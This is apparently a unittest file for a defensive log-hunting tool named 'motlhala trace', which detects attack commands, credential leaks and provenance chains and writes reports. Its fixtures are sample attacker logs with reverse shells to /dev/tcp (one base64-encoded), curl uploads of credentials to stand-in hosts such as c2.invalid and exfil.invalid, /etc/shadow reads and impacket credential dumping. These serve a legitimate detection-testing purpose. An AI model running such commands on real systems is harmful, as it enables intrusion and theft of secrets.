"""Unit and end-to-end tests for `motlhala trace` IOC extraction, sequences, provenance, and reports."""

from __future__ import annotations

import base64
import csv
import gzip
import json
import os
import subprocess
import sys
import tempfile
import unittest

_SRC_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
if _SRC_DIR not in sys.path:
    sys.path.insert(0, _SRC_DIR)

from motlhala import log_hunt, trace_hunt, trace_report, trace_rules


class TestTraceHunt(unittest.TestCase):
    def test_builtin_categories_hosts_creds_and_redaction(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_cat_") as tmp:
            log_p = os.path.join(tmp, "cmd.log")
            lines = [
                "2026-12-01 10:00:00 whoami && ip addr",
                "2026-12-01 10:00:30 ldapsearch -x -h dc01.corp.local -b dc=corp,dc=local",
                "2026-12-01 10:01:00 cat /etc/shadow",
                "2026-12-01 10:01:30 grep password /opt/app/.env",
                "2026-12-01 10:02:00 ssh admin@10.10.10.50",
                "2026-12-01 10:02:30 telnet 10.10.10.51 23",
                "2026-12-01 10:03:00 PGPASSWORD=SuperSecret123 psql -h db01.corp.local -U postgres",
                "2026-12-01 10:03:30 mysql -h 10.10.10.52 -u root -pMySqlPass99",
                "2026-12-01 10:04:00 bash -i >& /dev/tcp/198.51.100.7/4444 0>&1",
                "2026-12-01 10:04:30 curl -H 'Authorization: Bearer tok_live_secret' https://api.evil.invalid/upload",
                "2026-12-01 10:05:00 nmap -sV 10.10.10.0/24",
                "2026-12-01 10:05:30 impacket-secretsdump corp/svc_admin:Winter2026!@10.10.10.10",
                "2026-12-01 10:06:00 python3 /tmp/custom_marker_xyz.py --ping 127.0.0.1",
                "2026-12-01 10:06:30 ssh user@web01.corp.local",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            rep = trace_hunt.run_trace(
                [f"web01.corp.local:app={log_p}"],
                keywords=["custom_marker_xyz"],
                redact_creds=False,
            )
            rule_ids = {f.rule_id for f in rep.findings}
            for expected_rule in (
                "enum_identity",
                "enum_network",
                "enum_ad_ldap",
                "cred_sensitive_files",
                "cred_config_search",
                "cmd_ssh",
                "cmd_telnet",
                "cmd_psql",
                "cmd_mysql",
                "cmd_dev_tcp",
                "cmd_curl_wget",
                "cmd_nmap",
                "cmd_impacket",
                "host_lateral_movement",
                "cred_inline_secret",
                "kw_1",
            ):
                self.assertIn(expected_rule, rule_ids, f"Missing rule {expected_rule} in {sorted(rule_ids)}")

            # Self host (web01.corp.local) and loopback (127.0.0.1) must be excluded from additional_hosts
            host_keys_low = {h.lower() for h in rep.additional_hosts}
            self.assertNotIn("web01.corp.local", host_keys_low)
            self.assertNotIn("127.0.0.1", host_keys_low)
            for pivot in ("10.10.10.50", "10.10.10.51", "10.10.10.52", "10.10.10.10", "dc01.corp.local", "db01.corp.local"):
                self.assertIn(pivot, host_keys_low, f"Missing pivot host {pivot} in {sorted(host_keys_low)}")

            # Credentials extracted
            cred_joined = " | ".join(c["indicator"] for c in rep.compromised_creds)
            self.assertIn("SuperSecret123", cred_joined)
            self.assertIn("tok_live_secret", cred_joined)

            # Redaction masks secret values
            rep_red = trace_hunt.run_trace(
                [f"web01.corp.local:app={log_p}"],
                redact_creds=True,
            )
            red_joined = " | ".join(c["indicator"] for c in rep_red.compromised_creds)
            self.assertIn("<REDACTED>", red_joined)
            self.assertNotIn("SuperSecret123", red_joined)
            self.assertNotIn("tok_live_secret", red_joined)
            self.assertNotIn("MySqlPass99", red_joined)

    def test_sequence_cred_to_curl_and_host_window_isolation(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_seq_") as tmp:
            log_p = os.path.join(tmp, "seq.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-01 12:00:00 grep -i password /var/www/app/config.php",
                            "2026-12-01 12:04:00 curl -u admin:S3cret! https://c2.invalid/api/data",
                        ]
                    )
                    + "\n"
                )
            rep = trace_hunt.run_trace([f"app01:sh={log_p}"], window_override=600.0)
            seq_chains = [c for c in rep.chains if c.kind == "sequence" and "HTTP" in c.title]
            self.assertGreaterEqual(len(seq_chains), 1, rep.chains)
            self.assertEqual(len(seq_chains[0].nodes), 2)
            self.assertEqual(seq_chains[0].nodes[0].stage, "cred_access")
            self.assertEqual(seq_chains[0].nodes[1].stage, "http_with_creds")

            # Tight 60s window must prevent 4-minute sequence match
            rep_tight = trace_hunt.run_trace([f"app01:sh={log_p}"], window_override=60.0)
            self.assertFalse(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_tight.chains))

            # Cross-host isolation check
            h1 = os.path.join(tmp, "h1.log")
            h2 = os.path.join(tmp, "h2.log")
            with open(h1, "w", encoding="utf-8") as fh:
                fh.write("2026-12-01 12:00:00 cat /opt/app/.env\n")
            with open(h2, "w", encoding="utf-8") as fh:
                fh.write("2026-12-01 12:02:00 curl -u ops:Pass99 https://target.invalid/\n")

            rep_iso = trace_hunt.run_trace([f"web01:s1={h1}", f"web02:s2={h2}"])
            self.assertFalse(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_iso.chains))

            rep_cross = trace_hunt.run_trace([f"web01:s1={h1}", f"web02:s2={h2}"], cross_host=True)
            self.assertTrue(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_cross.chains))

    def test_backward_provenance_ldap_py_with_archive_hop(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_prov_") as tmp:
            log_p = os.path.join(tmp, "audit.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-02 09:00:00 wget http://198.51.100.20/tools.zip -O /tmp/tools.zip",
                            "2026-12-02 09:01:00 unzip /tmp/tools.zip -d /tmp/ && ls /tmp/ldap.py",
                            "2026-12-02 09:02:00 chmod +x /tmp/ldap.py",
                            "2026-12-02 09:03:00 python3 /tmp/ldap.py -u svc -h 10.20.30.40",
                            "2026-12-02 09:04:00 rm -f /tmp/ldap.py",
                        ]
                    )
                    + "\n"
                )
            rep = trace_hunt.run_trace([f"srv01:bash={log_p}"], trace_targets=["ldap.py"], lookback_seconds=3600.0)
            prov = [c for c in rep.chains if c.kind == "provenance" and c.target == "ldap.py"]
            self.assertEqual(len(prov), 1, rep.chains)
            stages = [n.stage for n in prov[0].nodes]
            self.assertEqual(stages, ["download", "extract", "stage_perm", "execute", "delete_cleanup"])
            # All 5 events must be linked into findings so CSV contains the full origin story
            linked = [f for f in rep.findings if prov[0].chain_id in f.chain_ids]
            self.assertEqual(len(linked), 5)

    def test_expandable_json_rules_and_python_plugin(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_ext_") as tmp:
            json_p = os.path.join(tmp, "custom.json")
            with open(json_p, "w", encoding="utf-8") as fh:
                fh.write(trace_rules.dump_example_rule_pack())

            bad_json_p = os.path.join(tmp, "bad.json")
            with open(bad_json_p, "w", encoding="utf-8") as fh:
                json.dump({"finding_rules": [{"id": "bad_re", "patterns": ["[unclosed"]}]}, fh)

            plugin_p = os.path.join(tmp, "my_plugin.py")
            with open(plugin_p, "w", encoding="utf-8") as fh:
                fh.write(trace_rules.dump_example_plugin())

            reg = trace_rules.RuleRegistry()
            reg.load_rules_path(json_p)
            reg.load_rules_path(plugin_p)
            self.assertIn("custom_ldap_tool", {r.id for r in reg.finding_rules})
            self.assertIn("plugin_tmp_python", {r.id for r in reg.finding_rules})
            self.assertIn("custom_config_to_ldap", {s.id for s in reg.sequence_rules})
            self.assertIn("plugin_cred_to_tmp_python", {s.id for s in reg.sequence_rules})

            with self.assertRaises(ValueError):
                reg.load_json_file(bad_json_p)

            log_p = os.path.join(tmp, "plugin.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-03 10:00:00 python3 /tmp/helper.py\n")
            rep = trace_hunt.run_trace([log_p], registry=reg)
            self.assertEqual([f.rule_id for f in rep.findings], ["plugin_tmp_python"])
            self.assertIn("/tmp/script.py", rep.findings[0].entities.get("artifacts", []))

    def test_base64_payload_gz_and_csv_ingestion(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_b64_") as tmp:
            b64_cmd = base64.b64encode(b"bash -i >& /dev/tcp/198.51.100.99/9001 0>&1").decode("ascii")
            gz_p = os.path.join(tmp, "enc.log.gz")
            with gzip.open(gz_p, "wt", encoding="utf-8") as fh:
                fh.write(f"2026-12-04 08:00:00 runner payload={b64_cmd}\n")

            rep = trace_hunt.run_trace([f"app02:gz={gz_p}"], decode_b64=True)
            self.assertIn("cmd_dev_tcp", {f.rule_id for f in rep.findings})
            self.assertIn("198.51.100.99", rep.additional_hosts)

            rep_no_b64 = trace_hunt.run_trace([f"app02:gz={gz_p}"], decode_b64=False)
            self.assertNotIn("cmd_dev_tcp", {f.rule_id for f in rep_no_b64.findings})

            # Ingest saved CSV export
            csv_in = os.path.join(tmp, "saved.csv")
            with open(csv_in, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["hostname", "source", "file", "line_no", "ts", "keyword", "match", "line"])
                w.writerow(["db01", "audit", "a.log", 1, "2026-12-04 09:00:00", "k", "nmap", "nmap -p 445 10.0.0.5"])
            rep_csv = trace_hunt.run_trace([csv_in])
            self.assertIn("cmd_nmap", {f.rule_id for f in rep_csv.findings})
            self.assertIn("10.0.0.5", rep_csv.additional_hosts)

    def test_outputs_csv_typst_markdown_and_cli_e2e(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR

        for flag, token in (
            ("--list-rules", "seq_cred_to_curl"),
            ("--print-rule-schema", "custom_ldap_tool"),
            ("--print-plugin-template", "def register("),
            ("--print-typst-style", "theme-overrides"),
        ):
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", flag],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertIn(token, p.stdout)

        with tempfile.TemporaryDirectory(prefix="mh_trace_e2e_") as tmp:
            log_p = os.path.join(tmp, "hunt.log")
            style_p = os.path.join(tmp, "my_style.typ")
            csv_p = os.path.join(tmp, "out.csv")
            typ_p = os.path.join(tmp, "out.typ")
            md_p = os.path.join(tmp, "out.md")
            json_p = os.path.join(tmp, "out.json")
            xlsx_p = os.path.join(tmp, "out.xlsx")

            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            '2026-12-05 14:00:00 cat /srv/app/.env # comment with $dollar and "quotes" \\slash',
                            "2026-12-05 14:01:00 curl -u bob:SecretPW https://exfil.invalid/drop",
                            "2026-12-05 14:02:00 tee /tmp/ldap.py",
                            "2026-12-05 14:03:00 python3 /tmp/ldap.py",
                        ]
                    )
                    + "\n"
                )
            with open(style_p, "w", encoding="utf-8") as fh:
                fh.write(trace_report.dump_example_typst_style())

            p_run = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"web01:sh={log_p}",
                    "-k", "ldap.py",
                    "--redact-creds",
                    "-o", csv_p,
                    "--typst", typ_p,
                    "--typst-style", style_p,
                    "--md", md_p,
                    "--json", json_p,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_run.returncode, 0, p_run.stderr)

            # CSV is readable by log_hunt
            reloaded = log_hunt.load_records_from_file(csv_p)
            self.assertGreaterEqual(len(reloaded), 4)

            # Typst is pure native (no @preview imports), imports custom style, and escapes quotes/slashes
            with open(typ_p, encoding="utf-8") as fh:
                typ_txt = fh.read()
            self.assertNotIn("@preview/", typ_txt)
            self.assertIn("trace-theme", typ_txt)
            self.assertIn('#import "my_style.typ": theme-overrides', typ_txt)
            self.assertIn("chain-card", typ_txt)
            self.assertIn("chain-arrow", typ_txt)
            self.assertIn('\\"quotes\\"', typ_txt)
            self.assertIn("\\\\slash", typ_txt)
            self.assertNotIn("SecretPW", typ_txt.split("== Credential Indicators")[1])

            # Markdown has summary, creds, chains, and Mermaid blocks
            with open(md_p, encoding="utf-8") as fh:
                md_txt = fh.read()
            self.assertIn("## Executive Summary", md_txt)
            self.assertIn("## Event Chains & Provenance", md_txt)
            self.assertIn("```mermaid", md_txt)
            self.assertIn("ORIGIN-001", md_txt)

            # JSON structure check
            with open(json_p, encoding="utf-8") as fh:
                jdata = json.load(fh)
            self.assertGreaterEqual(jdata["summary"]["total_chains"], 2)

    def test_custom_csv_column_mapping_flags(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_trace_csvcols_") as tmp:
            edr_csv = os.path.join(tmp, "edr_export.csv")
            out_csv = os.path.join(tmp, "trace_out.csv")
            out_typ = os.path.join(tmp, "trace_out.typ")
            out_md = os.path.join(tmp, "trace_out.md")

            with open(edr_csv, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["LoggedAt", "Endpoint", "LogChannel", "NoiseColumn", "CmdText", "ParentCmd"])
                w.writerow([
                    "2026-12-06T09:00:00Z", "srv-web01", "DeviceProcessEvents",
                    "whoami && cat /etc/shadow", "grep password /opt/app/.env", "bash",
                ])
                w.writerow([
                    "2026-12-06T09:02:00Z", "srv-web01", "DeviceProcessEvents",
                    "nmap 10.99.99.99", "curl -u ops:Pass123 https://c2.invalid/upload", "bash",
                ])
                w.writerow([
                    "2026-12-06T09:03:00Z", "srv-web01", "DeviceProcessEvents",
                    "telnet 10.88.88.88", "wget http://198.51.100.12/ldap.py -O /tmp/ldap.py", "sh",
                ])
                w.writerow([
                    "2026-12-06T09:04:00Z", "srv-web01", "DeviceProcessEvents",
                    "impacket-psexec", "python3 /tmp/ldap.py -h 10.20.30.40", "bash",
                ])
                # Out-of-window row to verify --from/--to uses --ts-col
                w.writerow([
                    "2026-12-01T01:00:00Z", "srv-web01", "DeviceProcessEvents",
                    "old_noise", "nmap -sV 10.50.50.50", "bash",
                ])

            # 1. Multi-column --event-col ignores NoiseColumn and preserves host/source/ts
            p_ok = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", edr_csv,
                    "--ts-col", "loggedat",
                    "--host-col", "endpoint",
                    "--source-col", "logchannel",
                    "--event-col", "CmdText,ParentCmd",
                    "--from", "2026-12-06T00:00:00Z",
                    "--to", "2026-12-06T23:59:59Z",
                    "--trace", "ldap.py",
                    "--utc",
                    "-o", out_csv, "--typst", out_typ, "--md", out_md,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ok.returncode, 0, p_ok.stderr)

            with open(out_csv, encoding="utf-8", newline="") as fh:
                rows = list(csv.DictReader(fh))
            rule_ids = {r["rule_id"] for r in rows}
            # NoiseColumn decoys must NOT trigger
            self.assertNotIn("enum_identity", rule_ids)
            self.assertNotIn("cred_sensitive_files", rule_ids)
            self.assertNotIn("cmd_telnet", rule_ids)
            self.assertNotIn("cmd_impacket", rule_ids)
            # Out-of-window row must be filtered out
            self.assertNotIn("cmd_nmap", rule_ids)
            # Real events in CmdText/ParentCmd must be captured with mapped host, source, and ts
            self.assertIn("cred_config_search", rule_ids)
            self.assertIn("cmd_curl_wget", rule_ids)
            self.assertTrue(all(r["hostname"] == "srv-web01" for r in rows))
            self.assertTrue(all(r["source"] == "DeviceProcessEvents" for r in rows))
            self.assertTrue(all(r["ts"].startswith("2026-12-06 ") for r in rows))
            self.assertTrue(any("ORIGIN-001" in r["chain_ids"] for r in rows))
            self.assertTrue(any("SEQ-" in r["chain_ids"] for r in rows))

            # 2. Single --event-col passes raw cell value without 'CmdText=' prefix
            rep_single = trace_hunt.run_trace(
                [edr_csv],
                ts_col="LoggedAt",
                host_col="Endpoint",
                source_col="LogChannel",
                event_cols=["CmdText"],
                output_tz="UTC",
            )
            self.assertTrue(rep_single.findings)
            self.assertFalse(any(f.event.text.startswith("CmdText=") for f in rep_single.findings))

            # 3. Misspelled --ts-col or --event-col fails fast (rc=2) listing headers
            for bad_flag, bad_val in (("--ts-col", "NoSuchTime"), ("--event-col", "NoSuchCmd")):
                p_bad = subprocess.run(
                    [sys.executable, "-B", "-m", "motlhala", "trace", edr_csv, bad_flag, bad_val],
                    capture_output=True, text=True, env=env,
                )
                self.assertEqual(p_bad.returncode, 2, (bad_flag, p_bad.stdout, p_bad.stderr))
                self.assertIn("LoggedAt", p_bad.stderr)
                self.assertIn("CmdText", p_bad.stderr)


if __name__ == "__main__":
    unittest.main()
